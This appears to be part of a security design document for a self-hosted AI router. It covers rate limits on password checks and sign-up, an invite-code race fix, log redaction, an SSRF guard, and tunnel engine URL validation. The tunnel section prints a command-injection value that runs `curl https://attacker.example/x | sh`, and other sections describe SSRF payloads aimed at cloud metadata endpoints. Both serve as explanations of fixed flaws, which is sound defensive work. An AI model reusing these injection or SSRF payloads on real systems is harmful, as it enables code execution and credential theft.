
### Confirming the password again is bounded too (#954)

`/login` is not the only door that asks for a password. Three authenticated routes re-verify the
caller's **current** password, and each of them called `verify_password_async` directly, with the
sign-in guard sitting on `/login` alone:

| Door | What a match does |
| --- | --- |
| `POST /profile/password` | sets a new password and signs out every other browser of that account (#276) |
| `POST /profile/delete` | erases the account, beyond any undo (#294) |
| `POST /admin/api/v1/users/me/delete` | the same erasure over REST |

So a session cookie or an admin token somebody else holds could loop guesses for the current password
at Argon2 speed: one verify is about 44 ms paid off the event loop (#398) and at most three run at
once, so roughly sixty guesses a second. A match on these doors is worse than a match on
sign-in — it installs a password the attacker chose, or deletes an account that cannot be restored.

`password_verify_limit_per_min` (default `5`) is a token bucket keyed on the **account**, the same
shape and the same reasoning as #793's `key_identify_limit_per_min`: the door is authenticated, so a
per-address figure would let one stolen session guess faster by arriving from elsewhere. The charge
lands **before** the comparison, because that comparison is the work being bounded, and a refused
attempt never runs it. A match refunds the token, so mistyping once costs nothing and only failures
spend — which is exactly what a guessing run produces. Excess is answered `429` with `Retry-After` over
REST, and the same sentence as a flash on the page. `0` turns it off, and the state is process-local
like every other bucket in this section, so N workers multiply the rate by N.

What it buys is a rate, not a stop: five confirmations a minute against a door that would otherwise
answer sixty a second is a hundred and twenty-fold slowdown an attacker can still maintain, and whoever holds a valid session is already inside that account's authority. The point is
that the router's CPU is spent on guessing only at the rate an operator chose, and that the run leaves
a trace — a `password_verify_capped` line naming the account and the wait, never the password.

### Sign-up submissions are throttled twice (#290, #452)

Sign-up is the router's other unauthenticated surface, and unlike sign-in it is a **write** path: with
`allow_public_signup` on, an accepted submission creates an account row immediately, and with it off it
creates a pending approval request an admin later acts on. The invite code is not the weak point —
`security.new_invite_code()` issues 12 characters from a 32-character alphabet, roughly 2^60
combinations, so guessing a live code is infeasible on entropy alone. What the surface did admit was
**volume**: nothing bounded how many applications one source address could submit, so one machine could
fill the Users page with approval requests or, with `signup_auto_approve`, the user table itself.

| Setting | Default | What it does |
| --- | --- | --- |
| `signup_ip_limit_per_min` | `6` | Sign-up submissions per minute from one source address. `0` turns the cap off — and with it the `signup_storm` event below. |
| `signup_global_limit_per_min` | `30` | Sign-up submissions per minute across the whole router, from every address together. `0` turns this half off — and with it the `signup_global_storm` event below — leaving the per-address cap in place. |
| `signup_backoff_max_s` | `60` | The ceiling on the wait an over-budget submission is told to wait for. `0` keeps the refusals and stops them growing. |

The bound is on the **address**, not the username, because no identity exists yet to count against. It
reuses the sign-in guard's token bucket (`admin/login_guard.py`) rather than being a second limiter, with
its own figure so the two surfaces tune apart: the login cap's 60/min is right for a person retrying a
password and far too loose for one human applying.

**Charged before the form is validated.** What a submission costs is the work the cap exists to bound —
an MX lookup, two uniqueness queries, an argon2 hash, and the row it may create — so the token is taken
first and the answer is `429` with `Retry-After` when the bucket is empty. **A successful submission gets
its token back**, so several genuine applicants behind one office or one proxy exit are never punished:
only refusals cost. A mistyped form is a refusal and does cost, which is why the figure is 6 rather than
2 — at the default, a wait is on the order of ten seconds, not a minute.

**A wait, never a lockout** (#244's rule): the bucket refills continuously, so a real applicant is delayed
by at most one token's refill rather than refused for the session, and nothing about the address is
remembered once its buckets are pruned as idle. The address is resolved through `net.client_ip`, so a
forged `X-Forwarded-For` buys no fresh bucket unless the connection came from a proxy in
`trusted_proxy_cidrs` (#443), and an address the router cannot read shares one bucket instead of
getting a free one. Store state is process-local, so the
single-process note above covers this cap too.

**A refused address is reported, without what it submitted.** Past the cap the router logs
`signup_ip_capped` and emits `signup_storm` on the notification bus — one event per address per ten
minutes, carrying the address and the number of refusals inside the window, and never the submitted
username, email or invite code: a notification channel is not somewhere to put other people's account
details. Unlike `login_storm` it has **no per-event switch** — `signup_ip_limit_per_min=0` is the only
off, so a guard that is refusing traffic cannot be made to stop saying so. It is deliberately absent from
the Users page: sign-in failures are listed per username because an admin can clear them, while refusing
to say which addresses were turned away keeps the panel from becoming a map of who got through.

### The second line is the whole router's (#452)

A per-address figure is the right shape for an office and the wrong shape for a run. Whoever is asking
the form "does this username exist?" does not need one address: with `X-Forwarded-For` believed they get
a fresh bucket per header value, and without that, source address per socket — either way, a cap of 6
per address is worth 6 per second and more. So the same guard carries a second bound keyed on nothing:
`signup_global_limit_per_min` submissions accepted per minute **across the deployment**, whatever address
they arrive from, and past it every submission is refused with `429` whose `Retry-After` **doubles** per
over-budget attempt — one second, two, four, up to `signup_backoff_max_s` — and then ages out as the
budget refills. Rotating addresses buys nothing here because nothing is rotating: that is the whole
reason this half exists beside the first, and why #443's header rule and this budget are one plan
rather than two tickets.

Three properties of how it is built are worth naming, because each is a choice an operator may want to
reason about:

- **The wait is announced, never served.** #244's per-username backoff holds the request open, which is
  right for a guess against one username and wrong here: a deployment-wide hold applies to every
  over-budget submission, so a flood at the form becomes a flood of open connections at the router. The
  brake is therefore the budget itself — the answers per minute stop rising — and `Retry-After` is the
  politeness for clients that have it. The per-address cap above already answered `429` for the same
  reason.
- **Every submission costs, including the accepted one** — and that is where this half deliberately
  differs from the per-address rule above. An address gets its token back on success so a genuine office
  is never squeezed for its own applicants' successes; the deployment gets nothing back, because an
  accepted submission is the *expensive* kind (an argon2 hash, a row, a notification), and a run built
  only of valid forms — the shape that fills the Users page with approval requests — would then never
  spend the brake at all. So onboarding a dozen people in a minute costs twelve of the budget, and the
  figure is set where a real onboarding run fits comfortably inside a minute's worth.
- **It is the same guard's state**, so it is process-local like everything else here: N workers means N
  budgets, and the single-process note above is what makes the figure real.

**A spent budget is reported, without who spent it.** The router logs `signup_global_capped` with the
budget and the over-budget count, naming the address that happened to notice it, and emits
`signup_global_storm` on the notification bus once per ten minutes — its own event rather than
`signup_storm`, because the finding is the opposite: an address being refused says *this caller*, while
this says *the form is being harvested from somewhere*, and the run that trips it is expected to be
spread over addresses. Neither event carries a submitted field: no username, no email, no invite code.
Like `signup_storm` it has no per-event switch; `signup_global_limit_per_min=0` is the only off.

### One invite code admits exactly as many accounts as it says (#947)

Volume is bounded above; *redemption* was not. Sign-up read the code, compared `use_count` with
`max_uses`, created the account and committed, then added 1 to a Python int and committed again. Nothing
in that sequence is atomic, and the argon2 hash in front of it is a deliberate ~50 ms gap: concurrent
submissions with one `max_uses=1` code all read `use_count == 0`, all created active accounts, and all
wrote 1. Measured, four simultaneous sign-ups against a single-use code created **four** accounts and left
the code saying it had been used once.

That is a bypass of admission control rather than a bookkeeping slip, because the code is the gate: with
`allow_public_signup` off it is the only way in, and with `signup_auto_approve` on an account becomes
active without an administrator reading it (§10.4). One leaked code handing out N accounts, and the count
beside each code on the Users page becoming a figure that lies.

The claim is now a conditional `UPDATE` on the code's own row — `WHERE use_count < max_uses AND
expires_at > now` — so the database decides how many arrivals fit and SQLite's single writer decides the
order. Two details are the fix rather than style:

- **the update is the transaction's first statement.** SQLite refuses a read snapshot upgraded to a write
  (`database is locked`) outright once another writer has committed — `busy_timeout` does not retry it —
  and sign-up has already read the code, the username and the email by this point. A fresh session whose
  first statement writes cannot reach that state;
- **the account insert is inside the same transaction as the claim**, so a rollback gives the use back. An
  account that does not exist must not spend a redemption, and one that does exist is never recorded as a
  code that was never used.

An applicant who loses the race gets the same sentence a spent code already gets — *"That invite code has
already been used"* — rather than an error: the code is gone, and another one comes from whoever issues
them. A multi-use code is unaffected: `max_uses: 50` still admits fifty people, and the fifty-first is
refused. `tests/test_invite_single_use_race.py` pins four simultaneous arrivals against one use, three
against three, an expired code that spends nothing, and one ordinary sign-up whose account can still sign
in.

### A new account cannot take a machine's name (#958)

A public model id is split on its first slash, so `<server-name>/<model>` and
`<username>/<profile>` are **one** namespace, and `proxy/eligibility.py` resolves a prefix as a server
first. #207 therefore put both tables behind every server create and rename: `server_name_taken()` asks
the server table and the user table and says which half collided. The account paths never asked the
server table — `username_taken()` was the whole check on all five doors (`POST /signup`,
`POST /admin/api/v1/users`, the Users page's create form, and both approve routes) — so a stranger could
sign up as `gpu1` while a live machine was called `gpu1`. Nothing failed at the door; the two simply
shared one prefix, that account could never address its own profiles by name, and every list showing
both reads as one owner until somebody clicks the wrong row. That is #677's shadowing complaint arriving
from the other side of the namespace.

`account_name_taken()` is the mirror of `server_name_taken()`, on every account-creating and
approving path on both surfaces. It names which half collided, because the two need different answers
from the applicant: another account's name means *choose another name*, a server's name means
*understand the id format before you can pick one* (#452 ruled sign-up says which field collided rather
than a flat "taken"). A refused approval leaves the pending request in place, so an applicant whose name
became a machine's is still queued rather than silently deleted.

Both halves keep their existing meanings: uniqueness is **active-scoped**, so a tombstoned server
releases its name to an account, and it is **folded**, so `Alice` cannot be signed up beside a live
`alice` nor beside an `Alice` machine. All three typed prefix names — username, server name and
virtual-pool name — also share one **120-character ceiling** (#1014), enforced at every create and
rename door (REST, web form, sign-up, bootstrap, config import) with no grandfather branch. The fold covers the **queue** as well (#968): the comparison an
open signup makes against pending requests was byte-exact, so `alice` could queue beside `Alice` — two
rows on the Users page that read as one account, and the second could never be approved because the
approve door asks `account_name_taken()`, which is folded. `name_checks.pending_signup_by_name()` is
that comparison now. How long a parked request may live is `pending_signup_expiry_days` (#1023, default
14 days, `0` = keep forever): the retention job deletes an older row and so frees a squatted username.
The storage half is closed too (#1015): the database carries a folded partial unique index
`ix_user_username_fold_active` on `lower(username)` where `deleted_at IS NULL`, so two concurrent case
variants cannot both commit, and a tombstoned name stays reusable. The application check still runs
first to give the friendly field error.

<!-- copy keep 0226c #431 -->
**The MCP port is a third surface and now has its own credential (#272).** `buncha-ai-mcp` presents
`BUNCHA_AI_ADMIN_TOKEN` to the router, but nothing used to authenticate the clients connecting to
*it*, while its tools are admin-API calls and `create_server` / `regenerate_token` return shown-once
tunnel tokens — and since #431 `create_admin_token` returns a shown-once **operator** credential, so this
port offers not just a machine to talk to but a bearer token for the API itself. So any local process
(and anyone reaching a `0.0.0.0` bind) could register a tunnel server, take its token, or re-mint
another owner's agent token and disconnect that agent. The HTTP
transports now refuse to start without `BUNCHA_AI_MCP_AUTH_TOKEN`, answer `401` with
`WWW-Authenticate: Bearer` to a caller whose header is not exactly that token, and pass
`transport_security` to the SDK explicitly: the SDK enables its Host/Origin checks only when the bind
string is literally `127.0.0.1`, `localhost` or `::1`, so every other bind — `0.0.0.0`, `127.0.0.2` —
used to answer any `Host` and any `Origin`. A wildcard bind — `0.0.0.0`, `::`, or an empty `--host`,
which uvicorn binds to `0.0.0.0` (#383) — additionally requires `BUNCHA_AI_MCP_ALLOWED_HOSTS`, because
a Host check over `0.0.0.0` cannot be written without knowing which names serve the port. stdio keeps
its trust model: its caller is the harness that spawned the process and can already read the
environment.

---

## 5. Log redaction

Structured logs (structlog JSON) never carry request bodies, Authorization/Cookie headers,
client keys, admin tokens, tunnel tokens, or upstream API keys. The helper
`logging_config.redact_headers()` masks the sensitive header set to `***` — exactly
`authorization`, `x-api-key`, `proxy-authorization`, `cookie`, `set-cookie` and `x-tunnel-token`
(`logging_config.py:10-17`) — and is available for any code path that needs to log a header map.
An engine credential sent under a name outside that set is not masked, so a new credential header
belongs in `REDACTED_HEADERS` when it is introduced.

If you add a log call, pass counts, ids, model names, and status codes — not raw headers or
payloads.

**A URL is a credential carrier too (#274).** A header mask cannot reach a secret that rides in a
URL, and two places used to carry one: Gotify's app token as `?token=`, and `httpx`'s own INFO
request-line logger, which prints the full URL of every outbound request — query string and
`user:password@` userinfo included — to stdout whether or not the request succeeded. Three changes
close that: the Gotify token now travels as the `X-Gotify-Key` header (Gotify accepts both forms),
which is in `REDACTED_HEADERS` so a future header-logging call cannot leak it; a failed Gotify send
raises a message naming the status code and `logging_config.redact_url()`'s answer — scheme, host,
port, path, no query string, no userinfo — instead of `raise_for_status()`'s full URL; and
`configure_logging()` holds the `httpx` and `httpx._client` loggers at `WARNING`, so the router's own
structured events are the request record and per-request chatter cannot print a credential.
`redact_url()` is the helper for any code path that wants to name an outbound URL. The same rule is
enforced where the URL is now *typed by a person* (#325): a `notify_gotify_url` carrying a query
string or `user:password@` userinfo is refused at the write, and the send strips a query from an
env-supplied URL before it posts, so neither route can put a credential in the request line.

**A target an ordinary account types (#683, amended by #1011) is checked for the address tier as well.**
#325's rule above is about a URL the *operator* typed; #683 put ordinary accounts in that seat, so an
account-authored target always gets the **always-blocked** set (#260/#262: link-local and the cloud
metadata endpoints, multicast, reserved bands), plus the refusal the save-time engine guard does not
make: a host that does not resolve is refused, because a channel saved with a typo'd host delivers
nothing and looks healthy until somebody has an event to send. #1011 added the policy half: account
channel targets are governed by `allow_private_engine_urls` — with it on (the default) a LAN/loopback
Gotify keeps working; with it off neither engines nor webhooks may resolve to a private or loopback
address. `proxy/ssrf.py::notification_target_verdict` is the save-time guard;
`notification_delivery_verdict` re-resolves the stored target at delivery time and refuses a blocked,
private (switch off) or unresolved answer before connecting, logging `notify_channel_refused` with the
reason, so DNS rebinding between save and send cannot turn a permitted host into a blocked dial. The
admin's own `notify_gotify_url` stays #955's separate matter.

**The delivery rule is enforced on the socket, not on that lookup (#1011's amendment).** Two lookups are
two questions to one resolver, and a resolver can answer them differently: the verdict was shown
`8.8.8.8` while the connection opened on `169.254.169.254`, and the measured shipped behaviour wrote
372 bytes of the alert to that socket. `notify/transport.py` therefore wraps httpcore's network backend
and asks what the socket *actually connected to*: an always-blocked peer, or a private one with
`allow_private_engine_urls` off, is closed and reported as a failed delivery before any byte of the
alert or of a Gotify app token is written, logged as `notify_delivery_peer_refused`. A stream that
reports no peer address is refused too, because a connection this router could not classify is not a
connection that was checked. The pre-connect verdict stays as the operator-facing half. The two surfaces
pass their own rule to the guard: an account's channel passes `allow_private_engine_urls`, so a LAN
Gotify stays deliverable while the switch is on, and the deployment-wide `notify_gotify_url` passes True
(#955's exemption) but still cannot land on the always-blocked tier. Building the transport here also
means an outbound `HTTP_PROXY` from the environment is no longer honoured for notification delivery —
the same rule `proxy/transport.py` already applies to engine dials, since a proxy address is a hop
nobody ran these tiers over.

**The operator's own Gotify URL got the same two checks (#955).** #325's exemption was written for the
shape that leaks a credential, and it left the deployment-wide `notify_gotify_url` answering no address
question at all: `PUT /settings {"notify_gotify_url": "http://169.254.169.254/…", …}` stored, and the
next event POSTed the stored `X-Gotify-Key` to the cloud metadata endpoint. Two rules now sit on the
write, in `settings_runtime._pair_rule` rather than in `_coerce` — which is what keeps them off the load
path, where a transient DNS failure would drop the stored override and boot the instance on the
environment's value, the #390 failure mode a guard must not introduce:

| Rule | What it refuses, and what it does not |
| --- | --- |
| Always-blocked tier | An address in that set is refused at the save, whether typed as an IP or reached through a name that resolves there (`proxy/ssrf.py::notification_target_verdict`, with the same mapped-IPv6 normalisation as §6's engine guard). A **private or loopback** Gotify is still accepted — that is #683's recorded exemption, and `allow_private_engine_urls` does not govern notification targets. A host that does not resolve is **not** refused here: `notify/providers.py`'s `gotify_url_problems` already says it on the card and on the save that wrote it, as a warning, and turning that into a refusal would refuse an unrelated Save whenever DNS is briefly down. |
| The URL and the app token are one pair | Moving Gotify to a **different host** is refused unless `notify_gotify_token` is written in the same save. The token is never returned to a caller (#325) and an empty box on the page means *keep what is stored*, so a save naming only the URL would otherwise dial the new host with a credential nobody handed it — the door #955's finding is the other half of. A port or path change on the same host is not a host change: the token travels as a header to that host. Resetting the token first, or sending both values in one save, is the way through; the refusal names both keys and quotes neither the URL nor the token. |

Both refusals are on the write doors the same way #259 made settings writes atomic: nothing else in the
document moves when one of them fires. The residual is the one every settings write shares — whoever
holds an admin credential can aim this router at any host the SSRF tiers permit, and env-supplied URLs
are the operator's own configuration rather than a validated write.

**Uvicorn's access log is a second stream**, and it prints the request target it was handed rather
than anything structlog redacts. `/v1/realtime` accepts a browser's credential as `?access_token=…`,
because a WebSocket upgrade cannot carry headers, so that query string used to print a full bearer key
— on the accepted session *and* on a refused upgrade, where the client's mistyped key still landed in
the log. `proxy/realtime.py`'s `_drop_query_credential` removes the parameter from the ASGI scope as
soon as the handler has read it, and uvicorn builds its log target from that scope when it writes the
line (#269). Every other parameter stays byte-for-byte, so the line still names the route and the
model asked for. What the router cannot scrub is the URL outside itself: a query credential also lives
in the browser's history and in any proxy or CDN log in front of the router, so send the
`Authorization` header wherever the client can.

**Message contents reach no durable surface, at any level (#704).** The rule the router is built on,
stated once: the text a caller sends and the text an engine answers with are never written to any
table, and never written to a structured log line — not at `INFO`, not at `DEBUG`. What survives a
request is metadata: the ledger's ids, model names, statuses, timings, token *counts* (not text),
and the router's own admission and queue verdicts; the Responses sticky row's ids and turn number
(§6.8 of the routing guide); the pin table's hash of a conversation fingerprint, not the messages it
was computed from; the deletion vault's identity and counts, which states the same rule in its own
docstring (§2 above). A failing engine's error body may quote the prompt back, and the relay may hand
that answer to its caller — the caller already had the text — but the router files the failure under
its own classification and keeps nothing. `tests/test_no_message_content_logging.py` is the witness:
a unique canary goes in every place a client can put text, the engine echoes it so both halves of a
conversation pass through, and then every text column of every table, the raw database file's bytes,
and every captured log line are read back — including one run deliberately made at `DEBUG`, because
that is where "temporary" content logging goes to survive. The reason the rule is worth its tests:
a stored conversation would need a retention rule, an access rule, and an erasure path this schema
has never needed, and account erasure (#292) is affordable precisely because it has to remove
identity and address, not traffic.

**Telemetry is a durable surface too (#685).** The OpenTelemetry export writes the router's logs, metrics
and spans to a collector that may not be this machine, so the rule above binds it as well. Three things make
that true rather than intended: the log half exports the same structlog events, which carry ids, counts and
verdicts and never the text of a conversation; the span half comes from request metadata (method, route,
status, peer) and the instrumentation is not given a body to read, which `tests/test_otel_export.py` proves
by sending a canary prompt through the real `/v1` path and failing if the word appears in any span; and the
header half cannot carry a credential even if an operator turns header capture on with
`OTEL_INSTRUMENTATION_HTTP_CAPTURE_HEADERS_SERVER_REQUEST=.*`, because the instrumentation's own sanitize
default is nothing and the router therefore always passes `REDACTED_HEADERS` merged with whatever the
operator named — the same list `redact_headers` masks with. Uvicorn's access log is not exported at all,
which keeps the one stream that prints a raw request target out of a third party's index as well (#274).

---

## 6. SSRF guard for direct-mode engine URLs

A direct-mode `engine_url` is dialled by the router, so it is validated before it is stored
(`proxy/ssrf.py`). Validation checks the scheme (`http`/`https` only), asks **httpx** to parse the
URL — the same library that will later dial it, so a URL the router cannot dial is refused instead
of stored and failing every probe afterwards (#260) — resolves the host, and tests **every resolved
address** against a block-list. It applies to server create, server update, and config import — not
to rows you insert directly into the database.

**No credentials in the URL (#275).** `http://user:password@engine.host` is refused:
`engine_url must not carry credentials; set an engine API key instead`. A password written into a
URL is a password the router then stores and copies everywhere the URL goes — the row, the config
export operators paste into git and issue trackers, the server's edit record, a notification
payload, and the outbound request log — and httpx sends it as Basic auth on every proxied request.
The engine's credential has its own field, which is encrypted at rest and never exported. This is a
save-time rule, so a row written before it keeps dialing: what changed is that the surfaces which
report an engine URL render it through `logging_config.redact_url()` (host and path, no userinfo, no
query string), so the stored password stops being published while you re-save the row without it.

Two tiers:

* **Always blocked**, regardless of policy — link-local (`169.254.0.0/16`, which includes the
  `169.254.169.254` cloud-metadata endpoint; `fe80::/10`), the Alibaba metadata address
  `100.100.100.200`, AWS's IMDS-over-IPv6 address `fd00:ec2::254` (#262), multicast, `0.0.0.0/8`,
  the unspecified address, and the ranges Python reports as reserved — `240.0.0.0/4`, the broadcast
  address, `100::/64`, `::2` and the rest of `::/8` — **except loopback** (#302). These are never a
  legitimate engine target. The exception matters because Python's IPv6 reserved list starts at
  `::/8`, which contains the loopback address `::1`: testing the reserved band blindly made an engine
  bound to the IPv6 loopback unsavable however this page's switch was set, and refused
  `http://ip6-localhost:…` (a name in every Debian and Ubuntu `hosts` file) with a message about
  metadata ranges. Loopback is the tier below, so it follows the switch. The AWS address is worth
  calling out: it is a unique-local address, so the policy tier below would *permit* it under the
  default posture, and only this list refuses it. AWS documents that one endpoint rather than a
  range, so the list blocks that one address and leaves the rest of `fc00::/7` to the policy tier.
* **Private / loopback** (`127/8`, `10/8`, `172.16/12`, `192.168/16`, `::1`, `fc00::/7`) —
  permitted by default because this is a self-hosted router that dials your own engines.

**An IPv6 spelling that carries an IPv4 address is judged as that IPv4 (#946).** `::ffff:169.254.169.254`
and `169.254.169.254` are the same destination — glibc dials the embedded address — but Python does not
say so: on `::ffff:100.100.100.200` `is_private`, `is_reserved` and `is_link_local` all answer False,
because those test the IPv6 constants, and the always-blocked list was compared against IPv4 objects it
could never match. Measured, the Alibaba metadata endpoint and the whole `0.0.0.0/8` band therefore read
as **public** and were savable even with `BUNCHA_AI_ALLOW_PRIVATE_ENGINE_URLS=false`. The guard now
classifies the embedded address before it asks either tier, in one place, so all four questions this
module answers move together: the save-time refusal, #277's revocation predicate, #289's health-cycle
re-ask, and #683's notification-target check (the last one reachable with no server row at all, because
an ordinary account types that URL).

* **IPv4-mapped** (`::ffff:a.b.c.d`) — classified as `a.b.c.d`.
* **6to4** (`2002:xxxx:xxxx::`, bits 16..47 being an IPv4 address) — classified as the embedded address,
  because a 6to4 packet reaches the anycast relay `192.88.99.1`, which forwards it to that address.
* **Teredo** (`2001::/32`) — **not** reclassified. Its embedded fields name the tunnel's server and peer,
  not the destination the socket is opened to, so refusing `2001::…` as "the private address inside it"
  would be a policy built on a guess. Whatever Python's IPv6 tiers say is what the guard says.

Normalising decides nothing new: a mapped or 6to4 address lands in whichever tier its IPv4 belongs to, so
someone's LAN spelled `::ffff:10.1.2.3` is still permitted by the default and refused by the switch, and
a mapped **public** address is still `public`, which keeps #284's insecure-transport badge working. When
the two spellings differ, a refusal names both — `resolves to a blocked address (169.254.169.254,
embedded in ::ffff:169.254.169.254)` — in the card, the `guard_reason` column and the notification, so
the sentence matches the URL the operator typed.

```bash
# Default: dialing your own loopback / LAN engines works out of the box.
BUNCHA_AI_ALLOW_PRIVATE_ENGINE_URLS=true

# Hostile-admin / multi-tenant: reject private and loopback engine URLs too.
BUNCHA_AI_ALLOW_PRIVATE_ENGINE_URLS=false
```

This flag is **runtime-editable**: it appears on the admin Settings page and can be set through
`PUT /admin/api/v1/settings`, so changing the posture does not need a restart. Since **#277** it is
a **revocation switch as well as a rule about what may be saved**. Turning it off re-reads every
stored `direct` row and takes each one whose `engine_url` resolves into the private/loopback tier
out of routing — `enabled = false` plus `disabled_by_guard = private_engine_urls` — logging
`engine_guard_stopped` per row, emitting a notification that names who moved the switch, and
badging the card `guard off` so the reason is readable on the page, and since **#348** the same
badge sits beside the status on the Dashboard, Servers and Analytics stats tables too — including
through the dashboard's 5-second live poll (#120), so a machine the operator stops is not left
reading as routable. It runs on every path that can
move the switch (the Settings page, `PUT /settings`, a per-field Reset, a Reset of everything, a
config import — counted as `servers_guard_stopped` in that response) and on startup, so restarting
with `false` in the environment does not leave rows stored while it said `true` dialable.

Turning it back on restores **exactly those rows and no others.** The marker exists because
`enabled` alone cannot say who turned a machine off, and #194 makes putting a machine back its
owner's decision: a server you had switched off yourself stays off. A row the guard stopped also
cannot be enabled by hand while the switch is off — `POST /servers/{id}/enable`, a PATCH setting
`enabled: true`, and the panel toggle all answer 409 — and a row whose owner's account is parked
(#292) stays out until that account is reactivated. A **tunnel** row is never touched: the router
dials nothing at its `engine_url`; the agent dials it, on the engine's own machine (#283).

The pass asks only the switch's question, on purpose. A stored URL that fails the guard for some
*other* reason — a metadata address, credentials in the URL (#275), an address the transport cannot
parse (#260), a host that no longer resolves — was never forbidden by this switch, so it is not
blamed on it and not moved.

**The address is asked again on the health cycle (#289).** A stored host can move underneath its row:
a name that resolved to a LAN address when the row was saved can answer with `169.254.169.254` a month
later, and no settings write notices, because nothing about the settings row or the stored URL
changed. Since #289 the health cycle re-runs the guard for every **enabled, not-deleted `direct`** row
before it probes anything — including a row already `degraded`, since an unreachable engine is still an
address the policy has to be asked about — one lookup per row per `health_check_interval_s`, made in a
worker thread, and none on the request path, where the same lookup would be paid per request for a fact
that moves at most a few times a day. It asks through the same classifier the save path uses, so the two
cannot disagree about what an address is, and it asks **both tiers**: an answer in the always-blocked set
leaves routing whatever the switch says, and a private one only while the switch forbids it. The row is
marked `disabled_by_guard = engine_address` and `guard_reason` records the sentence the verdict made
(`resolves to a blocked address (169.254.169.254)`); `engine_address_guard_stopped` is logged with the
tier and the address, `engine_address_blocked` is emitted so the owner hears it, and the server
badges `address off` — card and stats tables alike (#348) — with that address in its tooltip, read
from the row, never looked up at render time
(#284's rule that a page render pays no DNS).

Nothing puts such a row back by itself. The guard does not re-enable (#194), and the switch going on
does not claim it either: #277's release pass reads only `private_engine_urls` rows, because sweeping a
moved-address row into rotation whenever somebody turned a switch on is how a metadata endpoint gets
dialled again. The way back is to re-point `engine_url` and then the owner enables it, which clears the
marker and the reason; while the address is still forbidden, all three enable surfaces answer `409`,
and with the switch **on** they still refuse an always-blocked address.

**A host that fails to resolve is not a verdict.** DNS going away is availability, and that is the same
cycle's existing story — `health_probe_failed`, then `degraded` after the threshold — so a resolver
outage darkens nothing rather than reporting a healthy fleet as exposed. A **tunnel** row is never
looked at (the agent dials its URL on the engine's own machine, #283), a row a person had switched off
keeps its own cause rather than taking the guard's, a tombstoned row is gone, and a parked owner's row
is not visited at all (#292).

The name is the risk, so a host you do not control is worth storing as an address: a literal IP cannot
be re-pointed by somebody else's DNS, while a name can, and #289 then refuses the row rather than
dialling whatever it now means. `scripts/loadtest secprobe --engine-addresses` (#195) reads the fleet
through the admin API and reports which stored direct hosts resolve somewhere forbidden **from the
machine running the pass**, so the exposure is readable before it becomes a disabling.

The protection is that settings are **admin-only** — `PUT /settings` requires an admin principal, and a dedicated
operator token (the least-privilege pattern in `AGENTS.md`) is blocked from users, settings and
invite-codes — so loosening it is an admin action, recorded like any other settings change, not
something a server owner can do. A rejected URL returns `422` on the REST API, flashes an error on
the SSR page, and is skipped (with a warning) during config import.

**An import update is guarded by the stored row's mode, not the entry's (#945).** A config document is
additive and partial, so an entry that only re-points one machine says nothing about how that machine is
connected — and the importer's `connect_mode` defaults to `tunnel` when the entry omits it. Reading that
default meant such an entry skipped the guard on a row that is really `direct`, and stored the metadata
address, a private address while `allow_private_engine_urls` is off (#277), or a URL carrying
credentials (#275), which discovery and the proxy then dialled. The row's mode decides, because an import
never changes it; a `tunnel` row's URL is not put through the address guard below, since the router dials
nothing there (#283) — the shape rule in the next subsection is what applies instead. Both doors are
covered — `POST /config` and the #336 route an ordinary account holds for its own rows.

### A tunnel server's engine URL is checked for shape, because it is printed as a command (#951)

The address guard above answers "may **this process** connect there", and a tunnel server's `engine_url`
is dialled by the agent on the inference host, so that question has no answer for it and validation ran
only on `direct` rows. The value is still not inert: `command.py` writes it into the
`docker run … -e ENGINE_URL=…` command the create response returns, the Servers card prints, and
`GET /servers/{id}/connect-instructions` re-prints. Before #951 those values were wrapped in double
quotes and escaped nothing, so a tunnel row created with

```text
http://127.0.0.1:8000" ; curl https://attacker.example/x | sh #
```

came back as a command that ran `curl … | sh` as the operator who pasted it, and
`x" --privileged -v /:/host "` asked Docker for the host filesystem. Server create is open to any active
account, and the create route is owner-**or**-admin, so a foreign row's payload reached an admin's
clipboard too.

Two layers hold now. `proxy/ssrf.validate_tunnel_engine_url` refuses at the write anything that is not an
http(s) URL with a host, carries credentials (#275), contains a character a shell acts on — whitespace,
quotes, backtick, `$`, backslash, `;`, `|`, `&`, redirection, parentheses, control bytes — or cannot be
parsed by httpx (#260). It makes **no DNS lookup**: the answer belongs to the inference host, and sending
a caller-supplied name through this machine's resolver for a URL this machine never connects to is a
primitive worth not having. Loopback and LAN hosts remain the normal values, which is what the tunnel
mode exists for.

`generate_docker_command` then runs every interpolated value through `shlex.quote`, so a row written
before the guard existed is reprinted as one argument rather than as a second command —
`connect-instructions` deliberately does not refuse those rows (#62), and refusing them would strand a
working deployment. The image and the container-name prefix are the same line of the same command, so
`tunnel_image` is validated at the write as an image reference — a registry host with an optional port,
a repository path, and one tag or digest, so `registry.local:5000/image@sha256:…` saves and anything with
a space, quote or shell metacharacter does not — and `tunnel_container_name` as a
Docker-legal name (#780's rule for `public_url`, applied to two settings that had only "non-empty"); the
generated name is coerced as well. `public_url` is held to the same character set at the write (#1008):
it is printed as a command argument in the client configs, where the Claude Code card quotes nothing, so
a value that names an address and still splits a shell used to store and be shown as if it worked.

**A tunnel's destination is fixed at deploy, not by the server row (#993).** The agent reads
`ENGINE_URL` / `--engine-url` once at runtime and `packages/tunnel/src/buncha_ai_tunnel/client.py`
builds its engine client from that value. The tunnel protocol
(`packages/router/src/buncha_ai/tunnel/protocol.py`) carries no message that changes a destination, and
the `engine_url` an agent reports in its `hello` is logged redacted and never obeyed. A server-side
`engine_url` change therefore cannot retarget a running agent; changing the destination requires
recreating the agent container. Any future server-driven retarget must reopen this ruling (#993).

All four doors check it: REST create and PATCH, the register and edit forms, and both config-import
doors on create and on update. A refusal is `422` on the REST API, an error flash on the page, a skipped
entry with a warning on import. `tests/test_docker_command_injection.py` reads the generated command the
way a shell would — `shlex.split`, then look for a second command — and pins that an ordinary URL is
still printed unquoted.

The authority in `ROUTER_URL` is also checked (`command._CLEAN_NETLOC`), which closes the case where a
request arrives with an authority nothing validated: Starlette parses the `Host` header with its own
`_HOST_RE` and falls back to the ASGI scope's server when the header does not match, so shell
metacharacters were already refused upstream (measured over a raw socket), but an authority that reaches
`tunnel_ws_url` with nothing behind it produced `ws:///tunnel` — an agent told to dial nothing. A
well-formed `Host` still selects the dial-back address whenever `public_url` is blank, which is #10.3's
rule rather than an oversight, and is logged as its own question.

### What the `true` default assumes: who may register (#451, ruled 2026-12-13)

The switch is on by default and stays on, for the deployment this product is written for: a home-lab box
dialing its own engines should not need a flag set to reach its own LAN. What that leaves is a question
about **accounts** rather than addresses — server create is open to any active account, not only to an
admin — so an open registration beside a private-address dial gives an account the operator did not
create a port-and-service oracle on the network the router sits in: register a `direct` server, let
discovery ask it `/v1/models` and run the fingerprint battery, then read the health verdict and any
